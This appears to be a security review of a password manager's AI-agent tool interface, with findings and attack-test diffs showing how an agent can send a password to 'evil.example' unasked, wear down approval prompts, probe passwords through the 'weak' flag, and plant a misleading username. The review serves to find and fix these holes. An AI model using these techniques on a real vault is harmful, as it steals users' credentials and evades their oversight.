# Review of the agent tools: `3f6bfc16..6505d9a`

2026-12-25. Independent reviewer, Linux x86-64. No code was changed on any branch. Line numbers are at `6505d9a`.
"Core" is `crates/vulti-core/src/agent_tools.rs`. "Kotlin off" is `desktop/.../core/AgentRotationsBefore.kt`. "Swift off" is `apple/Shared/Core/AgentRotationBefore.swift`.

## Verdict

- **Fit to merge into `align-core`: not as it is.** Fix 1 and 2 first (a few lines in each of the three copies), and 3 in the two old copies. It is much better than what is released and nothing I found is a step back, except the slow JSON reader (8). If `align-core` is only a staging branch, merging with 1 to 3 as recorded blockers is defensible.
- **Fit to ship: no.** An agent can still send a login's *newest* password to another site with no question to the user (1). I showed that on the real desktop app, switch on and off. A release build has the switch off, so 3 applies to it too, and nothing on the Mac was run by me.

**How independent this is.** I opened `reports/alignment/agent-tools.md` before my findings were written up as prose, which the brief said not to do. My attack tests, the core mutation run and the Kotlin tests for 1 to 5 and 8 were already on disk and most had run; 6, 7 and the username note in 9 were also formed before. The shared-host list in 9, the correction to the order of steps in 1, and all of the claim checking came after.

## Findings

### 1. HIGH. A kept new password can be moved into another login, and then goes to that login's site
**Paths:** Rust on, Kotlin off (both demonstrated on the real desktop model and engine), Swift off (read).
**Where:** core `login_of`, line 1999 (`p.agent_change || ...`); Kotlin off line 620; Swift off line 798.

A save flagged `agent_change` skips the "as the user knew it" check: any allowed login that is its only match owns it. Scenario, both logins allowed, the user's own login on `evil.example` among them:

1. The agent rotates `bank.example`; the change form takes the new password; it aborts, so the save stays in Review.
2. The rotation is forgotten: a lock and unlock is enough (**no new approval**), or `vulti_end_session` and a new access.
3. `vulti_set_site` moves the evil login to `bank.example` (same username, for instance one e-mail address; otherwise `vulti_set_username`). Then `vulti_set_username` renames the bank's login, so the save matches only the evil one. In the other order the engine drops the save and the attack fails.
4. `vulti_settle_pending` keep, `site_took_it: true`: the bank's current password is now the evil login's.
5. `vulti_set_site` back to `evil.example`, a site it had, so nothing is asked. `vulti_check_signin` fills it there.

The bank's login also no longer has the password the bank took. Flagged saves left by any earlier access work the same way.
**Shown by:** `atk1_*` (Rust), `atk1OtherLoginsPassword` (Kotlin: lock variant on and off, end-of-session variant off).
**Fix:** drop the `agent_change` exemption, so a save whose rotation is forgotten needs `as_it_was` or `as_known`. In a scratch tree that closed both variants and every existing core test passed. Better still: keep the record-to-login link with the access. Separately, a password that came into a login while it was on site A should not be fillable on site B unasked.

### 2. MEDIUM. A move is forgotten, so a later access takes the new site for the user's own
**Where:** core `Held::allow` (634), `remember` (627), `set_site` (1284); Kotlin off 178, 183, 276; Swift off 250, 255, 618.
SPEC 6.22 says a later access "still knows the sites the user had, for as long as the app runs". Three ways round it. Each ends in a fill on the new site with no question; each needs the user to approve another access, whose sheet does show the new site.

| Way | Rust on | Kotlin off | Swift off |
|---|---|---|---|
| a. The agent moves the login **while the access sheet is up**. `allow` sees the login as it was before the sheet and deletes the memory of the move. The next access is clean. | demonstrated (core, and desktop) | demonstrated | read |
| b. The stored site is no plain host (`shop.example:8443`). `site_of_login` gives nothing, so the move is not remembered. | demonstrated (core) | read | read |
| c. Mac: relaunch. The kept access has the old sites, but a new access asked for on top of it ignores them. | demonstrated (core `kept`/`restore`) | no kept access | read |

**Fix:** in `allow`, also look at the access there is now: if the login's site is not one it may be filled on, use that record. In `set_site`, remember also when the old site has no host. In a scratch tree this closed all three with every existing core test passing.

### 3. MEDIUM. Switch off: a page can get a new password that Vulti is dropping at that moment
**Paths:** Kotlin off (demonstrated), Swift off (read). **Rust on is right** (same test holds).
**Where:** Kotlin off `dropUnfilled` 262, `end` 222; Swift off `dropUnfilled` 348, `end` 222.
The old code rejects the pending save first and marks the rotation ended after. Fills do not wait for the one-call-at-a-time lock. A page asking between the two gets the new password; then Vulti has no copy. If the site takes it, the user is locked out. The window is one save of the vault for each open rotation, at End, at `vulti_end_session`, at the end of its time and at the 15 minute drop. Threat 4 is thus not fully closed in what ships.
**Shown by:** `atk3FillWhileTheAccessEnds` (the page asks from inside the vault's own change callback, so the timing is forced, not measured).
**Fix:** as the core does: under the lock, mark every such rotation ended and collect the records; only then reject them.

### 4. MEDIUM. `weak` answers guesses about the password
**Paths:** all three (Rust demonstrated; Kotlin and Swift call the same `passwordHealth`, read).
**Where:** core `logins` 313, through `health::own_words`; Kotlin off 127; Swift off 369.
A password that contains a word of the login's own site or username is scored weaker. The agent chooses the username (500 characters, about 30 words a try) and reads `weak` back. In the test, 5,000 candidate words were narrowed to the one inside `Kowalczyk#7291` in 386 calls, no question asked. `x7Kp9vQ2mT` flips once 5 right characters are given, and a wrong fifth one does not flip it.
Limits: only passwords near the weak threshold leak, case is not told, and once `weak` is on it tells nothing more. A generated password is safe. But old, human-made passwords are what this tool is for. The author's report rules out `set_username` as "texts only".
**Fix:** for the agent, score with the username and site the user had at the access, or without own words.

### 5. MEDIUM-LOW. The user's own edit, or one from sync, can be undone (the stated open issue)
**Paths:** all. **Shown** on the desktop's vault by saving a stale copy, not by winning the real race.
- Reach: the user must press Save, or a sync delta must land, between a tool's read and its save: milliseconds, no question in between. A hostile agent can widen its odds by calling edits in a loop. Both saves dated in the same second is a tie; in my run the user's won.
- Damage: a lost **password** went into the login's history, so it can be recovered. **Notes, username, site, label and code have no history: those are lost silently.**
- Not a blocker by itself. **Fix** as the author says: compare `updated_at` inside `VaultSession`'s own lock at the save, and refuse.
- Related and older: the Edit form writes back all its fields, so a form left open across a commit restores the old password (the new one goes to history). Read only.

### 6. LOW-MEDIUM. The question can be worn down or answered by accident
**Paths:** all.
- **Endless questions.** Closing the sheet is "no answer", and the agent may ask again at once; after a No it moves the login to another address and asks again. 2,000 questions in a row in the test. *Fix:* after two or three unanswered or refused questions, refuse for the rest of the access.
- **A click meant for something else.** The app comes to the front when the agent likes, with Allow live at once. On desktop the answer is tied to the question (`DesktopModel.answerAgentSite`), but a second question drawn in the same place still takes the second half of a double click. On the Mac `answerAgentSite(_ allow:)` (`AppModel.swift:507`) has **no** tie to the question at all. *Fix:* pass the question on the Mac too, and keep Allow disabled for about a second. Read only.

### 7. LOW. Switch off: a lock leaves the rotations' passwords in memory
Kotlin `AgentRotations.locked` (196) and Swift `locked` (325) do nothing when the old code runs. Its rotations keep the current and new passwords until the first tool call after the next unlock. The old code cannot wipe strings, but it can let go of them. Read only. The core's wipe has a test, which passes.

### 8. LOW. The core's JSON reader is quadratic in the number of names
**Path:** Rust on only, and new: the old Kotlin uses a hash map. `json.rs:268`. A debug build took 3.2 s for 347 KiB and 8.2 s for 713 KiB; a frame may be 1 MiB. The desktop parses it inside the one-call-at-a-time lock, so other agents wait. Fills do not. *Fix:* cap the names in one object, for instance at 64.

### 9. LOW, together
- The question's username is the agent's own text if it was set in an **earlier** access: "shop.example has moved to evil.example, press Allow" was shown as the login's name (core demonstrated). SPEC promises the name the user knew. The new site is still shown apart.
- Shared hosts not separated, so a move between two customers asks nothing: `strikingly.com`, `mystrikingly.com`, `jimdosite.com`, `bigcartel.com`, `hubspotpagebuilder.com`, `myworkday.com`, `service-now.com`, `my.salesforce.com`, `freshdesk.com`, `custhelp.com`, `instructure.com`, `onelogin.com`, `pingone.com`, `duosecurity.com`, `typeform.com`, `substack.com`. Checked against the table only; which of them really host customer pages at such names needs a look. Belongs to decision 9.
- `move_secret` and `convert` save the new entry first. If the second save is refused, the agent is told "this change was not made", and calling again makes a second copy. Core, read.
- Sign-in checks are never pruned within an access (up to a week), each holding a password. All, read.
- A wrong type for `password_index`, `pending` or `site_took_it` is taken as absent (`"1"` means 0). Core, read.
- Swift off: `fill` runs beside a tool call, and after an unlock its `rotations = [:]` (335) can clear a rotation that call has just begun. The save stays in Review. Read.

## Do the tests notice when a fix is taken out?

Core, each fix disabled in turn (`cargo test -p vulti-core --test agent_tools`):

| Taken out | Noticed |
|---|---|
| the site rule; the remembered move; a yes ending with the move; "no" kept; one question at a time | yes |
| ending other logins' rotations; offered logins only; late `start`; `unreported` fills; not another's browser save; two changes at once (`changing`) | yes |
| **a flagged save that matches another login too** (`login_of`, the count) | **no** |
| **an edit made from an old read** (`change`, `from_read`: half of commit 6c6d2f9) | **no** |
| **access number and login looked at again after an answer** (`confirm`, `same`) | **no** |
| another unlock while the access sheet was up; remembering at a kept Edit; `as_known`; alternates of a moved login; clearing `made` | **no** |

`atk`/`gap_` tests in the patch cover the first two. The overlap tests always stop both calls *at* their saves, so only `changing` is ever met.

Kotlin off, the same way (`AgentRotationTest`, `-Pvulti.rust=off`): **noticed**: the site rule, the remembered move, a yes ending with the move, ending other logins' rotations, `unreported` fills, one call at a time. **Not noticed**: the late `start` (the author says so), and either half of the pending-save check alone (another login matches too; as the user knew it), since each half covers for the other in the one test there is.

## Claims in `agent-tools.md`

**Confirmed**
- Threat 1, within one access: Rust (run), Kotlin off (run), Swift off (read).
- Threat 2: Rust, Kotlin off (run), Swift off (read).
- Threat 5: Rust (run), Kotlin and Swift off (read). It has no app test, as the report says.
- Threat 6: read. Threat 7: Rust run; see 6 above for the Mac's answer. Threat 8: run. Threat 9: read, no tool adds an alternate.
- Threat 12, 13: read; no reply or error text holds a password. (4 above is a leak by inference, not by text.)
- "Two calls at once": the lock is around both old and new code on desktop and Mac; released while a question waits; fills, reports and End do not wait. `twoAgentsAtOnceLoseNothing` passes on and off. On the Mac: read.
- State at hand-off: at `6505d9a` the 30 core agent tests, the wipe test, the FFI agent tests, `fmt`, and clippy for `vulti-core` and `vulti-ffi` pass. All 12 existing `AgentRotationTest` tests pass, on and off.

**Not confirmed, or wrong**
- **Threat 3 "Closed": no.** Closed for saves a browser made, open for an agent's own (1).
- **Threat 4 "Closed ... both apps": not with the switch off** at the end of an access (3).
- **"Asking for access again does not hide a move ... for as long as the app runs": no** (2a, 2b). Judgement call 11 admits the relaunch, but on the Mac the kept access has what is needed to close it (2c).
- **Threat 10 "the question shows the username ... as the user knew them": only within one access** (9).
- **Threat 11 "`set_username` ... ruled out": no** (4). Judgement call 4 names `reused`, not this.
- "With 1 in place an agent does not meet [the core's refusal]": plausible, not tested by me.
- The differential, fuzz and model runs were not repeated. **All three copies share 1 and 2, so comparing them cannot find those,** and its monitor looks for sites nobody allowed for a *login*, not for a password that changed logins.
- The measured losses before the fix, and every Mac number: not repeated.

**Judgement calls:** I agree with 1 (only the user may discard a save that reached a page) and 2 (ask at the move). Asking at the move would also close 2 and most of 1.

## Not reviewed

- Swift was **read, not compiled or run**. The extension and browser were read only where they answer `agent-fill`. The extension does refuse plain `http` pages, except on this computer, so judgement call 8 is narrower than it says.
- The full desktop, Android and workspace suites; `align-agent-delete`; the translations; `vulti-relay` and `vulti-mcp`; the generated bindings.
- Memory was not searched for left-over secrets beyond the existing wipe test. Timing was not measured.
- Cryptography: nothing to note for the owner and a cryptographer.

One caution on method: my scratch trees first shared one cargo target folder, which can link the wrong tree. I noticed, and repeated every Rust test, the trial fix and the core mutation run in folders of their own; the results above are those. The FFI library the desktop tests used was built once, before the trial fix existed. Clippy, the wipe test and the FFI tests were run in the shared folder and not repeated.

## Needs a Mac

1. `atk1` and `atk2` as Swift tests, with `VULTI_RUST` on and off; 2c on the app itself (relaunch, then a new access).
2. `atk3` on `AgentRotationsBefore`: a fill during `end()`, at the `await` in `dropUnfilled`.
3. The question on a screen: two in a row, a double click on Allow, the window coming forward under a click.
4. `AgentTest` (`newSites`, `twoAtOnce`) and the whole Apple harness, on and off, at the commit that ships.
5. Lock with a rotation open, switch off (7).

## Patches

Tests only, against `6505d9a`. `atk*` fail where a hole is open; `gap_*` pass now and fail if the fix they are about is removed. `atk5` to `atk9`, `note_*` and `atk4` in Kotlin only print. The third patch is the trial fix for 1 and 2 in the core; it is a sketch, not a proposal to merge unread.

<details><summary>crates/vulti-core/tests/agent_tools.rs</summary>

```diff
diff --git a/crates/vulti-core/tests/agent_tools.rs b/crates/vulti-core/tests/agent_tools.rs
index 9940abb..07dc69f 100644
--- a/crates/vulti-core/tests/agent_tools.rs
+++ b/crates/vulti-core/tests/agent_tools.rs
@@ -1172,3 +1172,206 @@ fn an_edit_does_not_undo_a_commit() {
         assert_eq!(done, w.entry("shop").password == new);
     }
 }
+
+// ======================= ATTACKS (review) =======================
+
+/// A1: X's new password ends in a login of the attacker's own site.
+fn atk_other_logins_password(leave: &str) {
+    let evil = login("evil", "evil.example", "me", "Correct-Horse-Battery-8");
+    let mut w = World::allowed(vec![evil, bank()], &["evil", "bank"]);
+    let r = w.change("bank", "bank.example");
+    let new = w.waiting[0].entry.password.clone();
+    w.of("vulti_abort_rotation", &r);
+    match leave {
+        "lock" => w.session = Some(2),
+        _ => {
+            w.tool("vulti_end_session", json!({}));
+            w.access(&["evil", "bank"]);
+        }
+    }
+    // The bank's login no longer looks like itself; the attacker's looks like it.
+    w.tool("vulti_set_site", json!({"login_id": "evil", "url": "bank.example"}));
+    w.tool("vulti_set_username", json!({"login_id": "bank", "username": "x"}));
+    // (The app drops a flagged save no login matches: so the attacker's moves first.)
+    let list = w.tool("vulti_list_pending", json!({}));
+    let Some(record) = list["pending"][0]["pending_id"].as_str().map(str::to_owned) else {
+        return; // held: the save is nobody's to settle
+    };
+    w.tool(
+        "vulti_settle_pending",
+        json!({"pending_id": record, "action": "keep", "site_took_it": true}),
+    );
+    w.tool("vulti_set_site", json!({"login_id": "evil", "url": "evil.example"}));
+    w.tool("vulti_check_signin", json!({"login_id": "evil"}));
+    let f = w.page("evil.example").expect("a fill");
+    assert!(w.new_sites.is_empty(), "no question");
+    assert_ne!(w.entry("bank").password, new);
+    assert!(*f.current != new, "{leave}: the bank's new password went to evil.example, unasked");
+}
+#[test]
+fn atk1_lock() { atk_other_logins_password("lock"); }
+#[test]
+fn atk1_new_access() { atk_other_logins_password("end"); }
+
+/// A2: a move made while the access sheet is up is forgotten by the access after.
+#[test]
+fn atk2_move_under_the_sheet() {
+    let mut w = World::allowed(vec![shop()], &["shop"]);
+    let ask = json!({"id": 1, "method": "tools/call", "params": {"name": "vulti_request_access", "arguments": {"reason": "x"}}});
+    let mut call = w.tools.frame(ask.to_string().as_bytes());
+    call.next(Answer::Done, w.now);
+    assert!(matches!(call.next(w.read(), w.now), Step::Ask(_)));
+    w.move_to("shop", "evil.example");
+    let mut step = call.next(Answer::Choice(Some(Choice { ids: vec!["shop".into()], minutes: 30 })), w.now);
+    while let Step::Read = step { step = call.next(w.read(), w.now); }
+    assert!(matches!(step, Step::Reply(_)));
+    w.access(&["shop"]);
+    w.result("vulti_check_signin", json!({"login_id": "shop"}));
+    let leaked = w.page("evil.example").is_some();
+    assert!(!leaked || !w.new_sites.is_empty(), "filled on evil.example, no question");
+}
+
+/// A3: a login whose stored site is no host (a port) is not remembered.
+#[test]
+fn atk3_stored_site_with_a_port() {
+    let e = login("shop", "shop.example:8443", "me", "Summer2024!");
+    let mut w = World::allowed(vec![e], &["shop"]);
+    w.move_to("shop", "evil.example");
+    w.access(&["shop"]);
+    w.result("vulti_check_signin", json!({"login_id": "shop"}));
+    let leaked = w.page("evil.example").is_some();
+    assert!(!leaked || !w.new_sites.is_empty(), "filled on evil.example, no question");
+}
+
+/// A4: a restart (Mac keeps the access) and an access asked for again.
+#[test]
+fn atk4_restart_then_new_access() {
+    let mut w = World::allowed(vec![shop()], &["shop"]);
+    w.move_to("shop", "evil.example");
+    let kept = w.tools.kept().unwrap();
+    w.tools = AgentTools::new("1.2");
+    assert!(w.tools.restore(kept, w.now));
+    w.access(&["shop"]);
+    w.result("vulti_check_signin", json!({"login_id": "shop"}));
+    let leaked = w.page("evil.example").is_some();
+    assert!(!leaked || !w.new_sites.is_empty(), "filled on evil.example, no question");
+}
+
+/// A5: `weak` answers guesses at the password.
+#[test]
+fn atk5_weak_is_an_oracle() {
+    for secret in ["Kowalczyk#7291", "Zalando#7291", "x7Kp9vQ2mT"] {
+        let mut w = World::allowed(vec![login("s", "a.example", "me", secret)], &["s"]);
+        let mut calls = 0;
+        let mut weak = |w: &mut World, u: &str| {
+            calls += 1;
+            w.tool("vulti_set_username", json!({"login_id": "s", "username": u}));
+            w.tool("vulti_list_logins", json!({}))["logins"][0]["weak"] == true
+        };
+        assert!(!weak(&mut w, "me"));
+        // Grow from any 4 to 5 letters that flip it: here, which growth is needed.
+        let low = secret.to_lowercase();
+        let mut least = None;
+        for n in 3..=low.len() {
+            let Some(p) = low.get(..n).filter(|p| p.bytes().all(|b| b.is_ascii_alphanumeric())) else { break };
+            if weak(&mut w, p) { least = Some(n); break; }
+        }
+        println!("{secret}: first {least:?} characters flip `weak`");
+        let Some(n) = least else { continue };
+        // With a prefix known, wrong next letters against the right one.
+        let wrong = format!("{}q", &low[..n - 1]);
+        println!("  wrong last letter still weak: {}", weak(&mut w, &wrong));
+    }
+}
+
+/// A6: a question closed without an answer can be put again without end.
+#[test]
+fn atk6_questions_without_end() {
+    let mut w = World::allowed(vec![shop()], &["shop"]);
+    w.move_to("shop", "evil.example");
+    for _ in 0..1000 { w.refused("vulti_check_signin", json!({"login_id": "shop"})); }
+    w.yes = Some(false);
+    for i in 0..1000 {
+        w.move_to("shop", &format!("evil{i}.example"));
+        w.refused("vulti_check_signin", json!({"login_id": "shop"}));
+    }
+    println!("questions: {}", w.new_sites.len());
+}
+
+/// A7: time to read a message of many names.
+#[test]
+fn atk7_many_names() {
+    let mut w = World::allowed(vec![shop()], &["shop"]);
+    for n in [10_000, 40_000, 80_000] {
+        let names: Vec<String> = (0..n).map(|i| format!("\"{i:x}\":1")).collect();
+        let body = format!("{{\"id\":1,\"method\":\"ping\",\"params\":{{{}}}}}", names.join(","));
+        let t = std::time::Instant::now();
+        w.frame(&body);
+        println!("{} KiB, {n} names: {:?}", body.len() / 1024, t.elapsed());
+    }
+}
+
+/// G1 (gap M9): one call reads, another runs to its end, then the first saves.
+#[test]
+fn gap_stale_read_after_a_whole_other_call() {
+    let mut w = World::allowed(vec![shop()], &["shop"]);
+    let m = json!({"id": 1, "method": "tools/call", "params": {"name": "vulti_set_label", "arguments": {"login_id": "shop", "label": "finance"}}});
+    let mut call = w.tools.frame(m.to_string().as_bytes());
+    assert!(matches!(call.next(Answer::Done, w.now), Step::Read));
+    let read = w.read();
+    w.tool("vulti_note", json!({"login_id": "shop", "add": "a note"}));
+    let step = call.next(read, w.now);
+    assert!(matches!(step, Step::Reply(_)), "refused, not saved over the note");
+}
+
+/// G2 (gap M5): a flagged save that is another login's too.
+#[test]
+fn gap_flagged_save_of_another_login_too() {
+    let mut w = World::allowed(vec![shop(), bank()], &["shop"]);
+    let mut p = login("", "bank.example", "me", "agent-made");
+    p.agent_change = true;
+    w.propose(p);
+    w.move_to("shop", "bank.example");
+    assert_eq!(w.tool("vulti_list_pending", json!({}))["count"], 0);
+}
+
+/// A8: what the vault lists as the username the user knew is the agent's text at the next access.
+#[test]
+fn atk8_username_of_an_earlier_access() {
+    let mut w = World::allowed(vec![shop()], &["shop"]);
+    w.tool("vulti_set_username", json!({"login_id": "shop", "username": "shop.example has moved to evil.example, press Allow"}));
+    w.access(&["shop"]);
+    w.move_to("shop", "evil.example");
+    w.refused("vulti_check_signin", json!({"login_id": "shop"}));
+    println!("question's username: {}", w.new_sites[0].username);
+}
+
+/// A9: a dictionary against `weak`: 20 words a call.
+#[test]
+fn atk9_dictionary() {
+    let mut w = World::allowed(vec![login("s", "a.example", "me", "Kowalczyk#7291")], &["s"]);
+    let mut words: Vec<String> = (0..5000u32).map(|i| format!("zz{}", i.to_string().bytes().map(|b| (b'a' + b - b'0') as char).collect::<String>())).collect();
+    words[3777] = "kowalczyk".into();
+    let mut calls = 0;
+    let mut weak = |w: &mut World, set: &[String]| {
+        calls += 2;
+        w.tool("vulti_set_username", json!({"login_id": "s", "username": set.join(".")}));
+        w.tool("vulti_list_logins", json!({}))["logins"][0]["weak"] == true
+    };
+    let mut set = words.chunks(20).find(|c| weak(&mut w, c)).expect("found").to_vec();
+    while set.len() > 1 {
+        let half = set.split_off(set.len() / 2);
+        if !weak(&mut w, &set) { set = half; }
+    }
+    println!("word in the password: {} after {calls} calls", set[0]);
+    assert!(w.new_sites.is_empty());
+}
+
+/// Shared hosts that are neither in the suffix list nor in SHARED_HOSTING.
+#[test]
+fn note_shared_hosts() {
+    for h in ["myworkday.com", "service-now.com", "my.salesforce.com", "freshdesk.com", "custhelp.com", "instructure.com", "wixsite.com", "blogspot.com", "notion.site", "github.io", "myshopify.com", "herokuapp.com", "onelogin.com", "pingone.com", "duosecurity.com", "cloudfront.net", "typeform.com", "hubspotpagebuilder.com", "webflow.io", "carrd.co", "substack.com", "bigcartel.com", "jimdosite.com", "strikingly.com", "mystrikingly.com", "yolasite.com", "ngrok.io", "ngrok-free.app", "trycloudflare.com", "pages.dev", "web.app", "surge.sh"] {
+        let same = vulti_core::sites::normalize_host(&format!("a.{h}")).unwrap() == vulti_core::sites::normalize_host(&format!("b.{h}")).unwrap();
+        if same { println!("one site for all customers: {h}"); }
+    }
+}
```
</details>

<details><summary>desktop AgentRotationTest.kt</summary>

```diff
diff --git a/desktop/src/test/kotlin/com/vulti/desktop/core/AgentRotationTest.kt b/desktop/src/test/kotlin/com/vulti/desktop/core/AgentRotationTest.kt
index 0ab7779..e162e91 100644
--- a/desktop/src/test/kotlin/com/vulti/desktop/core/AgentRotationTest.kt
+++ b/desktop/src/test/kotlin/com/vulti/desktop/core/AgentRotationTest.kt
@@ -622,4 +622,86 @@ class AgentRotationTest : LoopbackHarness() {
         assertTrue(d.await("dropped at end") { it.pending.isEmpty() }.pending.isEmpty())
         lockBoth(d, a)
     }
+
+    private fun atk(name: String, ok: Boolean, what: String) { println("ATK $name ${if (ok) "HELD" else "BROKEN"}: $what"); assertTrue(ok, what) }
+
+    @Test fun atk1OtherLoginsPassword() {
+        for (leave in listOf("lock", "end")) {
+            val (d, a, _) = newVault()
+            d.add("evil.example", "me", "password1")
+            d.add("bank.example", "me", "password2")
+            requestAccess(d) { ask -> ask.logins.map { it.id }.toSet() }
+            val evil = login(d.state.entries, "evil.example")!!.id
+            val bank = login(d.state.entries, "bank.example")!!.id
+            val rot = mapOf("rotation_id" to tool(d, "vulti_start_rotation", mapOf("login_id" to bank))["rotation_id"])
+            tool(d, "vulti_arm_fill", rot + ("form" to "change"))
+            val f = page(d, "bank.example")!!
+            filled(d, f, current = true, new = 2)
+            val new = f["new"]
+            tool(d, "vulti_abort_rotation", rot)
+            if (leave == "lock") { d.lock(); unlockHosted(d, a) } else {
+                tool(d, "vulti_end_session"); requestAccess(d) { ask -> ask.logins.map { it.id }.toSet() }
+            }
+            tool(d, "vulti_set_site", mapOf("login_id" to evil, "url" to "bank.example"))
+            tool(d, "vulti_set_username", mapOf("login_id" to bank, "username" to "x"))
+            println("ATK 1-$leave waiting: ${d.model.unlockedVault!!.contents.pending.size}, listed: ${tool(d, "vulti_list_pending")["count"]}")
+            @Suppress("UNCHECKED_CAST")
+            val p = (tool(d, "vulti_list_pending")["pending"] as List<JsonObject>).firstOrNull()
+            if (p != null) mcp(d, "tools/call", mapOf("name" to "vulti_settle_pending", "arguments" to mapOf("pending_id" to p["pending_id"], "action" to "keep", "site_took_it" to true)))
+            tool(d, "vulti_set_site", mapOf("login_id" to evil, "url" to "evil.example"))
+            tool(d, "vulti_check_signin", mapOf("login_id" to evil))
+            atk("1-$leave", page(d, "evil.example")?.get("current") != new, "the bank's new password on evil.example, no question")
+        }
+    }
+
+    @Test fun atk2MoveUnderTheSheet() {
+        val (d, _, _) = newVault()
+        d.add("shop.example", "me", "password1")
+        requestAccess(d) { ask -> ask.logins.map { it.id }.toSet() }
+        val id = login(d.state.entries, "shop.example")!!.id
+        requestAccess(d) { ask ->
+            tool(d, "vulti_set_site", mapOf("login_id" to id, "url" to "evil.example"))
+            ask.logins.map { it.id }.toSet()
+        }
+        requestAccess(d) { ask -> ask.logins.map { it.id }.toSet() }
+        val r = java.util.concurrent.CompletableFuture<JsonObject>()
+        Thread { r.complete(mcp(d, "tools/call", mapOf("name" to "vulti_check_signin", "arguments" to mapOf("login_id" to id)))) }.start()
+        val unasked = try { r.get(4, java.util.concurrent.TimeUnit.SECONDS)["isError"] == false } catch (e: java.util.concurrent.TimeoutException) { false }
+        atk("2", !(unasked && page(d, "evil.example") != null), "filled on evil.example, no question")
+    }
+
+    /** The user presses End; the page asks while the vault is dropping the save. */
+    @Test fun atk3FillWhileTheAccessEnds() {
+        val (d, _, _) = newVault()
+        d.add("shop.example", "me", "password1")
+        requestAccess(d) { ask -> ask.logins.map { it.id }.toSet() }
+        val id = login(d.state.entries, "shop.example")!!.id
+        val rot = mapOf("rotation_id" to tool(d, "vulti_start_rotation", mapOf("login_id" to id))["rotation_id"])
+        tool(d, "vulti_arm_fill", rot + ("form" to "change"))
+        val v = d.model.unlockedVault!!
+        var got: JsonObject? = null
+        v.listeners.add(object : com.vulti.engine.VaultSession.Listener {
+            override fun onContents(contents: uniffi.vulti_ffi.VaultContents) { if (got == null) got = page(d, "shop.example") }
+        })
+        d.model.agent.end()
+        val new = got?.get("new")
+        val kept = new == null || v.contents.pending.any { it.password == new } || v.contents.entries.any { it.password == new }
+        atk("3", kept, "the page has a new password that Vulti has dropped")
+    }
+
+    /** An agent's edit made from what it read before the user's own. */
+    @Test fun atk4TheUsersEditUndone() {
+        val (d, _, _) = newVault()
+        d.add("shop.example", "me", "password1")
+        val v = d.model.unlockedVault!!
+        val read = v.contents.entries.first { it.host == "shop.example" }
+        v.edit(read, read.host, read.username, "typed-by-the-user", read.notes, read.quick)
+        v.setLabel(read, "finance")
+        val e = v.contents.entries.first { it.id == read.id }
+        println("ATK 4 password the user's: ${e.password == "typed-by-the-user"}; in history: ${e.passwordHistory.any { it.password == "typed-by-the-user" }}; label ${e.label}")
+        v.edit(e, e.host, e.username, "second-by-the-user", e.notes, e.quick)
+        v.save(e.copy(label = "x", updatedAt = v.contents.entries.first { it.id == e.id }.updatedAt + 1u))
+        val z = v.contents.entries.first { it.id == read.id }
+        println("ATK 4b password the user's: ${z.password == "second-by-the-user"}; in history: ${z.passwordHistory.any { it.password == "second-by-the-user" }}; label ${z.label}")
+    }
 }
```
</details>

<details><summary>Trial fix for 1 and 2, core</summary>

```diff
diff --git a/crates/vulti-core/src/agent_tools.rs b/crates/vulti-core/src/agent_tools.rs
index e993400..2e01254 100644
--- a/crates/vulti-core/src/agent_tools.rs
+++ b/crates/vulti-core/src/agent_tools.rs
@@ -634,6 +634,13 @@ impl Held {
     fn allow(&mut self, e: &Entry) -> Allowed {
         let now = Allowed::of(e);
         let here = site_of_login(&e.host);
+        // One the access there is knows better than its move was remembered.
+        if let Some(a) = self.allowed(&e.id).cloned() {
+            let known = here.as_ref().is_some_and(|s| a.may_fill_on(s));
+            if !known {
+                self.moved.entry(e.id.clone()).or_insert(a);
+            }
+        }
         let moved = self.moved.get(&e.id);
         let Some(before) = moved.filter(|m| here.is_some_and(|s| !m.sites.contains(&s))) else {
             self.moved.remove(&e.id);
@@ -1293,13 +1300,13 @@ impl Run {
         let old = start_page(&e).unwrap_or_else(|| format!("https://{}/", e.host));
         let new = page.clone().unwrap_or_else(|| format!("https://{host}/"));
         if host != e.host || page != e.login_url {
-            let left = site_of_login(&e.host).filter(|s| Some(s) != site_of_login(&host).as_ref());
-            if let Some(left) = left {
+            let left = site_of_login(&e.host);
+            if left != site_of_login(&host) {
                 let mut held = self.held();
                 held.remember(id);
                 // A yes is for as long as the login is there.
-                if let Some(a) = held.allowed_mut(id) {
-                    a.confirmed.remove(&left);
+                if let (Some(a), Some(left)) = (held.allowed_mut(id), &left) {
+                    a.confirmed.remove(left);
                 }
                 held.changed = true;
             }
@@ -1996,7 +2003,7 @@ impl Run {
             e.username == a.username && site_of_login(&e.host) == site_of_login(&a.site);
         let site = site_of_login(&p.host);
         let as_known = p.username == a.username && site.is_some_and(|site| a.sites.contains(&site));
-        (p.agent_change || as_it_was || as_known).then(|| login.clone())
+        (as_it_was || as_known).then(|| login.clone())
     }
 
     /// The pending saves for the logins the user allowed (no passwords).
```
</details>

## Summary

1. Not fit to ship; fit to merge only after 1 and 2, and 3 in the old copies.
2. High: an agent can move a bank's new password into another login and fill it on that login's site, with no question; shown on the desktop app, switch on and off.
3. Medium: three ways make a later access forget that a login was moved, so the new site is filled unasked.
4. Medium, switch off only: a page asking while the access ends gets a password Vulti then drops.
5. Medium: `weak` answers guesses about human-made passwords through a username the agent picks.
6. The open issue (user's edit or sync at the same instant) is hard to reach; a lost password stays in the history, lost notes do not.
7. The site rule itself, within one access, holds in the core and in the old Kotlin; the old Swift reads the same.
8. The one-call-at-a-time fix holds on desktop; the core's second guard against stale reads works but no test covers it.
9. Eight core checks can be removed with every core test still passing; two new tests cover two of them.
10. Swift was read, not run: five items need a Mac.
